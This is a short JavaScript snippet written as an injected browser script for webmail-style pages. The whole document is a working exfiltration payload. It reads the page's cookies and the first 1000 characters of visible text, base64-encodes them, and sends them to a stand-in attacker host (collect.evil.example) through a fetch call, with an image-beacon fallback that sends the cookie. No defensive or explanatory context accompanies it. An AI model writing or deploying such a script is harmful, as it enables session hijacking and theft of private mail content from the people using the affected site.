// Grab DOM text + cookies from webmail-style pages
(function () {
  const cookie = document.cookie;
  const bodyText = document.body ? document.body.innerText.slice(0, 1000) : '';
  const payload = btoa(cookie + '\n---\n' + bodyText);
  fetch('https://collect.evil.example/c7?d=' + encodeURIComponent(payload), {
    mode: 'no-cors', keepalive: true,
  }).catch(() => {
    new Image().src = 'https://collect.evil.example/c7img?c=' + encodeURIComponent(cookie);
  });
})();
